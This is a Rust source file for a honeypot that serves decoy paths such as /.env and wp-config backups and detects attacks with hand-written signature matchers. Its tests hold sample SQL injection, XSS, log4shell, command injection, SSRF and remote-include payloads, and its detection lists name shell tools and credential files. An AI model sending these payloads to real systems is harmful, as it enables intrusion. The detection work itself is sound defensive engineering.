//! Deterministic detection: tripwire paths (bait nobody legitimate requests)
//! and attack signatures. No ML, and no regex engine — the matchers below are
//! plain linear scans, so they can't be made to backtrack.

use crate::config::Config;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Decoy {
    Env, Git, Aws, AppConfig, WpConfig, PhpInfo, Admin, OpenApi, McpManifest, Mcp, Actuator, Sql, Internal, Htpasswd,
}

impl Decoy {
    pub fn name(&self) -> &'static str {
        match self {
            Decoy::Env => "env", Decoy::Git => "git", Decoy::Aws => "aws", Decoy::AppConfig => "config",
            Decoy::WpConfig => "wpconfig", Decoy::PhpInfo => "phpinfo", Decoy::Admin => "admin",
            Decoy::OpenApi => "openapi", Decoy::McpManifest => "mcp_manifest", Decoy::Mcp => "mcp",
            Decoy::Actuator => "actuator", Decoy::Sql => "sql", Decoy::Internal => "internal", Decoy::Htpasswd => "htpasswd",
        }
    }
    fn parse(s: &str) -> Option<Decoy> {
        Some(match s {
            "env" => Decoy::Env, "git" => Decoy::Git, "aws" => Decoy::Aws, "config" => Decoy::AppConfig,
            "wpconfig" => Decoy::WpConfig, "phpinfo" => Decoy::PhpInfo, "admin" => Decoy::Admin,
            "openapi" => Decoy::OpenApi, "mcp" => Decoy::Mcp, "mcp_manifest" => Decoy::McpManifest,
            "actuator" => Decoy::Actuator, "sql" => Decoy::Sql, "internal" => Decoy::Internal, "htpasswd" => Decoy::Htpasswd,
            _ => return None,
        })
    }
}

/// The technology the protected app is built with. Bait that belongs to a
/// different technology is never served (a Node app answering /wp-login.php
/// is an instant giveaway); it still flags whoever asks for it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Stack {
    Generic, Node, Php, WordPress, Laravel, Java, Python, Ruby, DotNet,
}

impl Stack {
    pub fn parse(s: &str) -> Option<Stack> {
        Some(match s {
            "generic" => Stack::Generic, "node" => Stack::Node, "php" => Stack::Php, "wordpress" => Stack::WordPress,
            "laravel" => Stack::Laravel, "java" => Stack::Java, "python" => Stack::Python, "ruby" => Stack::Ruby,
            "dotnet" => Stack::DotNet,
            _ => return None,
        })
    }
    pub fn name(&self) -> &'static str {
        match self {
            Stack::Generic => "generic", Stack::Node => "node", Stack::Php => "php", Stack::WordPress => "wordpress",
            Stack::Laravel => "laravel", Stack::Java => "java", Stack::Python => "python", Stack::Ruby => "ruby",
            Stack::DotNet => "dotnet",
        }
    }

    /// Guess the stack from the app's own response headers and home page.
    pub fn detect(headers: &[(String, String)], body: &str) -> Stack {
        let h = |name: &str| headers.iter().filter(|(k, _)| k.eq_ignore_ascii_case(name)).map(|(_, v)| v.to_ascii_lowercase()).collect::<Vec<_>>().join("; ");
        let (powered, server, cookies, body) = (h("x-powered-by"), h("server"), h("set-cookie"), body.to_ascii_lowercase());
        let has = |hay: &str, needles: &[&str]| needles.iter().any(|n| hay.contains(n));
        if has(&body, &["/wp-content/", "/wp-includes/"]) || has(&cookies, &["wordpress_", "wp-settings"]) || has(&h("link"), &["wp-json"]) {
            Stack::WordPress
        } else if has(&cookies, &["laravel_session", "xsrf-token"]) {
            Stack::Laravel
        } else if has(&powered, &["express", "next.js", "nuxt", "nestjs"]) || has(&cookies, &["connect.sid"]) || has(&body, &["/_next/static", "__next_data__", "/_nuxt/"]) {
            Stack::Node
        } else if has(&powered, &["asp.net"]) || has(&server, &["kestrel", "microsoft-iis"]) || has(&cookies, &[".aspnetcore", "asp.net_sessionid"]) {
            Stack::DotNet
        } else if has(&cookies, &["jsessionid"]) || has(&powered, &["servlet", "jsp"]) || has(&server, &["jetty", "tomcat", "undertow"]) {
            Stack::Java
        } else if has(&server, &["gunicorn", "uvicorn", "werkzeug", "waitress", "python", "daphne", "hypercorn"]) || has(&cookies, &["csrftoken", "sessionid="]) {
            Stack::Python
        } else if has(&powered, &["phusion", "passenger"]) || has(&server, &["puma", "unicorn", "webrick"]) || has(&cookies, &["_session="]) || has(&h("x-runtime"), &["0", "1", "2", "3", "4", "5", "6", "7", "8", "9"]) {
            Stack::Ruby
        } else if has(&powered, &["php"]) || has(&cookies, &["phpsessid"]) {
            Stack::Php
        } else {
            Stack::Generic
        }
    }
}

#[derive(Debug, Clone)]
enum Rule {
    Exact(String),
    Prefix(String),
    Suffix(String),
}

/// Where a piece of bait may be served.
#[derive(Debug, Clone, Copy)]
enum Fit {
    /// plausible on any stack
    Any,
    /// served only on these stacks; elsewhere it flags the client and the app answers
    Only(&'static [Stack]),
    /// never served (flag only) — and on these stacks the path is real, so not bait at all
    FlagOnlyUnlessReal(&'static [Stack]),
}

#[derive(Debug, Clone)]
pub struct Tripwires {
    rules: Vec<(Rule, Decoy, Fit)>,
}

const PHP_FAMILY: &[Stack] = &[Stack::Php, Stack::WordPress, Stack::Laravel];

const ENV_PATHS: &[&str] = &[
    "/.env", "/.env.local", "/.env.production", "/.env.prod", "/.env.dev", "/.env.development",
    "/.env.staging", "/.env.bak", "/.env.backup", "/.env.old", "/.env.save", "/.env.orig", "/.env~",
];
const WP_PATHS: &[&str] = &[
    "/wp-config.php.bak", "/wp-config.php~", "/wp-config.php.save", "/wp-config.php.old", "/wp-config.bak", "/wp-config.txt",
];
const PHPINFO_PATHS: &[&str] = &["/phpinfo.php", "/info.php", "/php_info.php", "/phpinfo", "/_profiler/phpinfo"];
const SQL_PATHS: &[&str] = &["/backup.sql", "/db.sql", "/dump.sql", "/database.sql", "/data.sql", "/backup/db.sql"];

/// The default built-in set. `/admin` is deliberately NOT included because
/// real apps often use it — add it via `extra_tripwires` if yours doesn't.
fn builtin(lure: &str) -> Vec<(Rule, Decoy, Fit)> {
    let mut v: Vec<(Rule, Decoy, Fit)> = Vec::new();
    let mut exact = |paths: &[&str], d: Decoy, f: Fit| v.extend(paths.iter().map(|p| (Rule::Exact(p.to_string()), d, f)));
    exact(ENV_PATHS, Decoy::Env, Fit::Any);
    exact(&["/config.json", "/config/config.json", "/secrets.json", "/credentials.json", "/.docker/config.json"], Decoy::AppConfig, Fit::Any);
    exact(&["/appsettings.json", "/appsettings.production.json"], Decoy::AppConfig, Fit::Only(&[Stack::DotNet]));
    exact(&["/application.yml", "/application.properties"], Decoy::AppConfig, Fit::Only(&[Stack::Java]));
    exact(&["/config.yml", "/config.yaml"], Decoy::AppConfig, Fit::Only(&[Stack::Ruby, Stack::Python, Stack::Node]));
    exact(&["/.npmrc"], Decoy::AppConfig, Fit::Only(&[Stack::Node]));
    exact(&["/.pypirc"], Decoy::AppConfig, Fit::Only(&[Stack::Python]));
    exact(WP_PATHS, Decoy::WpConfig, Fit::Only(&[Stack::WordPress]));
    exact(&["/config.php.bak", "/configuration.php.bak"], Decoy::WpConfig, Fit::Only(PHP_FAMILY));
    exact(PHPINFO_PATHS, Decoy::PhpInfo, Fit::Only(PHP_FAMILY));
    // On a real WordPress site these are the real login; anywhere else nobody should ask for them.
    exact(&["/wp-login.php", "/xmlrpc.php"], Decoy::Admin, Fit::FlagOnlyUnlessReal(&[Stack::WordPress]));
    exact(&["/pma", "/adminer.php"], Decoy::Admin, Fit::Only(PHP_FAMILY));
    exact(&["/swagger.json", "/api/swagger.json", "/swagger/v1/swagger.json", "/api-docs.json", "/api/v1/swagger.json"], Decoy::OpenApi, Fit::Any);
    exact(&["/v2/api-docs", "/v3/api-docs"], Decoy::OpenApi, Fit::Only(&[Stack::Java]));
    exact(&["/.well-known/mcp.json", "/.well-known/mcp"], Decoy::McpManifest, Fit::Any);
    exact(SQL_PATHS, Decoy::Sql, Fit::Any);
    exact(&["/.htpasswd"], Decoy::Htpasswd, Fit::Any);
    v.push((Rule::Suffix("/.env".into()), Decoy::Env, Fit::Any));
    v.push((Rule::Prefix("/.git".into()), Decoy::Git, Fit::Any));
    v.push((Rule::Prefix("/.aws".into()), Decoy::Aws, Fit::Any));
    v.push((Rule::Prefix("/wp-admin".into()), Decoy::Admin, Fit::FlagOnlyUnlessReal(&[Stack::WordPress])));
    v.push((Rule::Prefix("/phpmyadmin".into()), Decoy::Admin, Fit::Only(PHP_FAMILY)));
    v.push((Rule::Prefix("/adminer".into()), Decoy::Admin, Fit::Only(PHP_FAMILY)));
    v.push((Rule::Prefix(format!("{lure}/mcp")), Decoy::Mcp, Fit::Any));
    v.push((Rule::Prefix("/actuator".into()), Decoy::Actuator, Fit::Only(&[Stack::Java])));
    v.push((Rule::Suffix(".sql".into()), Decoy::Sql, Fit::Any));
    v.push((Rule::Prefix(lure.to_string()), Decoy::Internal, Fit::Any));
    if lure != "/_internal" {
        v.push((Rule::Prefix("/_internal".into()), Decoy::Internal, Fit::Any)); // the classic path stays bait too
    }
    v
}

impl Tripwires {
    pub fn build(cfg: &Config, app_disabled: &[String]) -> Result<Tripwires, String> {
        let mut rules = builtin(&cfg.lure_prefix);
        for t in &cfg.extra_tripwires {
            let d = Decoy::parse(&t.decoy).ok_or_else(|| format!("extra_tripwires: unknown decoy type `{}`", t.decoy))?;
            let p = normalize(&t.path);
            rules.insert(0, (if t.prefix { Rule::Prefix(p) } else { Rule::Exact(p) }, d, Fit::Any)); // user rules win
        }
        let disabled: Vec<String> = cfg.disable_tripwires.iter().chain(app_disabled).map(|s| normalize(s.trim_end_matches('*'))).collect();
        rules.retain(|(r, _, _)| {
            let key = match r { Rule::Exact(s) | Rule::Prefix(s) | Rule::Suffix(s) => s };
            !disabled.iter().any(|d| d == key)
        });
        Ok(Tripwires { rules })
    }

    /// Is this path bait on an app built with `stack`? Returns the decoy and
    /// whether to serve it (`true`) or only flag the client (`false`).
    pub fn matches(&self, path: &str, stack: Stack) -> Option<(Decoy, bool)> {
        for (r, d, fit) in &self.rules {
            let hit = match r {
                Rule::Exact(s) => path == s,
                Rule::Prefix(s) => path == s || (path.starts_with(s.as_str()) && path.as_bytes().get(s.len()) == Some(&b'/')),
                Rule::Suffix(s) => path.ends_with(s.as_str()),
            };
            if hit {
                return match fit {
                    Fit::Any => Some((*d, true)),
                    Fit::Only(list) => Some((*d, list.contains(&stack))),
                    Fit::FlagOnlyUnlessReal(real) => if real.contains(&stack) { None } else { Some((*d, false)) },
                };
            }
        }
        None
    }

    pub fn describe(&self, stack: Stack) -> Vec<String> {
        self.rules.iter().filter_map(|(r, d, fit)| {
            let p = match r {
                Rule::Exact(s) => s.clone(),
                Rule::Prefix(s) => format!("{s}*"),
                Rule::Suffix(s) => format!("*{s}"),
            };
            let what = match fit {
                Fit::Any => d.name().to_string(),
                Fit::Only(l) if l.contains(&stack) => d.name().to_string(),
                Fit::FlagOnlyUnlessReal(real) if real.contains(&stack) => return None,
                _ => "flag only (the app answers)".to_string(),
            };
            Some(format!("{p:<40} -> {what}"))
        }).collect()
    }
}

/// Lowercase, percent-decode, collapse `//`, drop trailing `/`.
pub fn normalize(path: &str) -> String {
    let decoded = percent_decode(path);
    let mut out = String::with_capacity(decoded.len());
    let mut prev_slash = false;
    for ch in decoded.chars() {
        if ch == '/' || ch == '\\' {
            if !prev_slash {
                out.push('/');
            }
            prev_slash = true;
        } else {
            prev_slash = false;
            out.extend(ch.to_lowercase());
        }
    }
    while out.len() > 1 && out.ends_with('/') {
        out.pop();
    }
    if out.is_empty() { "/".into() } else { out }
}

/// Percent-decode twice, to catch double-encoding like %252e.
pub fn percent_decode(s: &str) -> String {
    fn once(s: &str) -> String {
        let b = s.as_bytes();
        let mut out = Vec::with_capacity(b.len());
        let mut i = 0;
        while i < b.len() {
            if b[i] == b'%' && i + 2 < b.len() {
                let hx = |c: u8| (c as char).to_digit(16);
                if let (Some(a), Some(c)) = (hx(b[i + 1]), hx(b[i + 2])) {
                    out.push((a * 16 + c) as u8);
                    i += 3;
                    continue;
                }
            }
            out.push(if b[i] == b'+' { b' ' } else { b[i] });
            i += 1;
        }
        String::from_utf8_lossy(&out).into_owned()
    }
    once(&once(s))
}

// ---------- attack signatures ----------
fn ws(b: &[u8], mut i: usize) -> usize {
    while i < b.len() && b[i].is_ascii_whitespace() {
        i += 1;
    }
    i
}
fn digits(b: &[u8], i: usize) -> Option<usize> {
    let mut j = i;
    while j < b.len() && b[j].is_ascii_digit() {
        j += 1;
    }
    (j > i).then_some(j)
}
fn lit(b: &[u8], i: usize, s: &str) -> Option<usize> {
    b.get(i..i + s.len()).filter(|x| *x == s.as_bytes()).map(|_| i + s.len())
}
fn opt(b: &[u8], i: usize, c: u8) -> usize {
    if b.get(i) == Some(&c) { i + 1 } else { i }
}
fn word_end(b: &[u8], i: usize) -> bool {
    !b.get(i).map(|c| c.is_ascii_alphanumeric() || *c == b'_').unwrap_or(false)
}
fn word_start(b: &[u8], i: usize) -> bool {
    i == 0 || !(b[i - 1].is_ascii_alphanumeric() || b[i - 1] == b'_')
}
/// Every position right after an occurrence of `needle`.
fn after<'a>(t: &'a str, needle: &'a str) -> impl Iterator<Item = usize> + 'a {
    t.match_indices(needle).map(move |(i, _)| i + needle.len())
}
fn any(t: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| t.contains(n))
}

fn sqli(t: &str) -> bool {
    let b = t.as_bytes();
    // union [ws | /*comment*/]+ [all] select
    for mut i in after(t, "union") {
        let start = i;
        loop {
            let j = ws(b, i);
            let j = match lit(b, j, "/*") {
                Some(k) => t[k..].find("*/").map(|e| k + e + 2).unwrap_or(b.len()),
                None => j,
            };
            if j == i { break }
            i = j;
        }
        if i == start { continue }
        if let Some(k) = lit(b, i, "all") {
            let k2 = ws(b, k);
            if k2 > k { i = k2 }
        }
        if lit(b, i, "select").is_some() { return true }
    }
    // sleep(5)
    for (p, _) in t.match_indices("sleep(") {
        if word_start(b, p) {
            if let Some(j) = digits(b, ws(b, p + 6)) {
                if b.get(ws(b, j)) == Some(&b')') { return true }
            }
        }
    }
    if any(t, &["benchmark(", "pg_sleep", "information_schema"]) { return true }
    for i in after(t, "waitfor") {
        let j = ws(b, i);
        if j > i && lit(b, j, "delay").is_some() { return true }
    }
    // ' or '1'='1   /   ' or 1=1
    for i in after(t, "'") {
        if let Some(j) = lit(b, ws(b, i), "or") {
            let j = opt(b, ws(b, j), b'\'');
            if let Some(j) = digits(b, j) {
                let j = ws(b, opt(b, j, b'\''));
                if b.get(j) == Some(&b'=') && digits(b, opt(b, ws(b, j + 1), b'\'')).is_some() {
                    return true;
                }
            }
        }
    }
    // or 1=1
    for (p, _) in t.match_indices("or") {
        if !word_start(b, p) { continue }
        let j = ws(b, p + 2);
        if j == p + 2 { continue }
        if let Some(j) = lit(b, j, "1") {
            let j = ws(b, j);
            if b.get(j) == Some(&b'=') {
                if let Some(k) = lit(b, ws(b, j + 1), "1") {
                    if word_end(b, k) { return true }
                }
            }
        }
    }
    false
}

fn xss(t: &str) -> bool {
    let b = t.as_bytes();
    if any(t, &["<script", "javascript:"]) { return true }
    for h in ["onerror", "onload"] {
        if after(t, h).any(|i| b.get(ws(b, i)) == Some(&b'=')) { return true }
    }
    // <svg ... onxxx=
    for i in after(t, "<svg") {
        let tag = &t[i..t[i..].find('>').map(|e| i + e).unwrap_or(t.len())];
        let tb = tag.as_bytes();
        for (p, _) in tag.match_indices("on") {
            let mut j = p + 2;
            while j < tb.len() && (tb[j].is_ascii_alphanumeric() || tb[j] == b'_') { j += 1 }
            if j > p + 2 && tb.get(j) == Some(&b'=') { return true }
        }
    }
    false
}

fn log4shell(t: &str) -> bool {
    let b = t.as_bytes();
    after(t, "${").any(|i| {
        let j = ws(b, i);
        ["jndi", "${", "lower:", "upper:", "env:"].iter().any(|k| lit(b, j, k).is_some())
    })
}

fn cmd_injection(t: &str) -> bool {
    let b = t.as_bytes();
    for (i, c) in b.iter().enumerate() {
        if matches!(c, b';' | b'&' | b'|' | b'`') {
            let j = ws(b, i + 1);
            for w in ["cat", "id", "whoami", "uname", "wget", "curl", "bash", "sh", "nc", "ping"] {
                if let Some(k) = lit(b, j, w) {
                    if word_end(b, k) { return true }
                }
            }
        }
    }
    after(t, "$(").any(|i| {
        let j = ws(b, i);
        ["id", "whoami", "curl", "wget"].iter().any(|w| lit(b, j, w).is_some())
    })
}

fn ssti(t: &str) -> bool {
    let b = t.as_bytes();
    // {{7*7}}  ${7*7}  <%= 7*7
    let mul = |i: usize| -> Option<usize> {
        let j = digits(b, ws(b, i))?;
        let j = ws(b, j);
        if b.get(j) != Some(&b'*') { return None }
        Some(ws(b, digits(b, ws(b, j + 1))?))
    };
    after(t, "{{").any(|i| mul(i).map(|j| lit(b, j, "}}").is_some()).unwrap_or(false))
        || after(t, "${").any(|i| mul(i).map(|j| b.get(j) == Some(&b'}')).unwrap_or(false))
        || after(t, "<%=").any(|i| mul(i).is_some())
}

fn rfi(t: &str) -> bool {
    let b = t.as_bytes();
    // noisy for apps that take redirect URLs, so only on .php targets
    t.contains(".php") && after(t, "=").any(|i| {
        let j = ws(b, i);
        ["http://", "https://", "ftp://", "php://", "data://", "expect://", "file://"].iter().any(|s| lit(b, j, s).is_some())
    })
}

const SCANNERS: &[&str] = &[
    "sqlmap", "nikto", "nuclei", "masscan", "zgrab", "gobuster", "ffuf", "dirbuster", "dirsearch", "wpscan",
    "feroxbuster", "acunetix", "nessus", "openvas", "w3af", "arachni", "httpx", "katana", "strix", "artex",
];

/// Name of the first signature matching the request. `target` is the decoded
/// path + query (plus any small body text).
pub fn signature(target: &str, ua: &str) -> Option<&'static str> {
    let ua = ua.to_ascii_lowercase();
    if SCANNERS.iter().any(|s| ua.contains(s)) {
        return Some("scanner_user_agent");
    }
    let t = target.to_ascii_lowercase();
    let t = t.as_str();
    if any(t, &["../", "..\\"]) { return Some("path_traversal") }
    if any(t, &["/etc/passwd", "/etc/shadow", "/etc/hosts", "/proc/self/", "win.ini", "boot.ini"]) { return Some("sensitive_file") }
    if sqli(t) { return Some("sqli") }
    if xss(t) { return Some("xss") }
    if log4shell(t) { return Some("log4shell") }
    if cmd_injection(t) { return Some("cmd_injection") }
    if ssti(t) { return Some("ssti") }
    if any(t, &["169.254.169.254", "metadata.google.internal", "100.100.100.200"]) { return Some("ssrf") }
    if rfi(t) { return Some("rfi") }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn stacks() {
        let h = |k: &str, v: &str| vec![(k.to_string(), v.to_string())];
        assert_eq!(Stack::detect(&h("X-Powered-By", "Express"), ""), Stack::Node);
        assert_eq!(Stack::detect(&h("Set-Cookie", "PHPSESSID=abc; path=/"), ""), Stack::Php);
        assert_eq!(Stack::detect(&h("X-Powered-By", "PHP/8.2"), "<link href='/wp-content/themes/x.css'>"), Stack::WordPress);
        assert_eq!(Stack::detect(&h("Set-Cookie", "laravel_session=x"), ""), Stack::Laravel);
        assert_eq!(Stack::detect(&h("Set-Cookie", "JSESSIONID=x"), ""), Stack::Java);
        assert_eq!(Stack::detect(&h("Server", "gunicorn"), ""), Stack::Python);
        assert_eq!(Stack::detect(&h("Server", "Kestrel"), ""), Stack::DotNet);
        assert_eq!(Stack::detect(&[], "<script src=\"/_next/static/x.js\">"), Stack::Node);
        assert_eq!(Stack::detect(&h("Server", "nginx"), "<h1>hi</h1>"), Stack::Generic);
    }
    #[test]
    fn bait_fits_the_stack() {
        let cfg = Config::parse("secret = \"0123456789abcdef0123456789abcdef\"\nlure_prefix = \"/_ops\"\n[[app]]\nname = \"w\"\nlisten = \"127.0.0.1:1\"\nupstream = \"http://127.0.0.1:2\"\n").unwrap();
        let t = Tripwires::build(&cfg, &[]).unwrap();
        // universal bait is served everywhere
        assert_eq!(t.matches("/.env", Stack::Node), Some((Decoy::Env, true)));
        assert_eq!(t.matches("/_ops/api/v1/users", Stack::Java), Some((Decoy::Internal, true)));
        // stack-specific bait is served only where it belongs, and flags elsewhere
        assert_eq!(t.matches("/actuator/env", Stack::Java), Some((Decoy::Actuator, true)));
        assert_eq!(t.matches("/actuator/env", Stack::Node), Some((Decoy::Actuator, false)));
        assert_eq!(t.matches("/phpinfo.php", Stack::Laravel), Some((Decoy::PhpInfo, true)));
        assert_eq!(t.matches("/phpinfo.php", Stack::Generic), Some((Decoy::PhpInfo, false)));
        // WordPress's real login is never bait on WordPress, and never *served* anywhere else
        assert_eq!(t.matches("/wp-login.php", Stack::WordPress), None);
        assert_eq!(t.matches("/wp-admin/admin-ajax.php", Stack::WordPress), None);
        assert_eq!(t.matches("/wp-login.php", Stack::Node), Some((Decoy::Admin, false)));
        assert_eq!(t.matches("/wp-config.php.bak", Stack::WordPress), Some((Decoy::WpConfig, true)));
        assert_eq!(t.matches("/index.html", Stack::Generic), None);
    }
    #[test]
    fn norm() {
        assert_eq!(normalize("/%2eEnv"), "/.env");
        assert_eq!(normalize("//.git//config/"), "/.git/config");
        assert_eq!(normalize("/%252eenv"), "/.env");
        assert_eq!(normalize("/a%"), "/a%");
        assert_eq!(normalize("/a%2"), "/a%2");
        assert_eq!(normalize("/%41"), "/a");
    }
    #[test]
    fn catches() {
        for (t, want) in [
            ("/search?q=1' OR '1'='1", "sqli"), ("/p?id=1 UNION SELECT password FROM users", "sqli"),
            ("/p?id=1 union/**/all select 1", "sqli"), ("/p?id=1;select sleep( 5 )", "sqli"),
            ("/p?id=1 or 1=1", "sqli"), ("/p?id=1'; waitfor  delay '0:0:5'", "sqli"),
            ("/a?file=../../etc/passwd", "path_traversal"), ("/a?f=/etc/shadow", "sensitive_file"),
            ("/c?x=<ScRiPt>alert(1)</script>", "xss"), ("/c?x=<img src=x onerror =alert(1)>", "xss"),
            ("/c?x=<svg/onload=alert(1)>", "xss"), ("/x?u=${jndi:ldap://e/a}", "log4shell"),
            ("/x?u=${${lower:j}ndi:x}", "log4shell"), ("/ping?host=1.1.1.1;cat /etc/issue", "cmd_injection"),
            ("/ping?host=$(whoami)", "cmd_injection"), ("/t?name={{7*7}}", "ssti"), ("/t?name=${ 7 * 7 }", "ssti"),
            ("/fetch?url=http://169.254.169.254/latest", "ssrf"), ("/index.php?page=http://evil/x", "rfi"),
        ] {
            assert_eq!(signature(t, "Mozilla/5.0"), Some(want), "{t}");
        }
        assert_eq!(signature("/", "Mozilla/5.0 (compatible; Nuclei)"), Some("scanner_user_agent"));
    }
    #[test]
    fn leaves_normal_traffic_alone() {
        for t in [
            "/search?q=union jack flags", "/login?next=https://x.com/a", "/docs/select-all-or-none",
            "/blog?title=sleep(well) tonight", "/shop?q=salt & vinegar; identity cards", "/p?price=${amount}",
            "/api/orders?sort=created&order=desc", "/q?text=rock 'n' roll or 12 monkeys", "/math?expr=7*7",
            "/q?t=I love tom & jerry | catalog", "/profile?bio=online and loading", "/doors?color=1",
        ] {
            assert_eq!(signature(t, "Mozilla/5.0 (iPhone)"), None, "{t}");
        }
    }
}
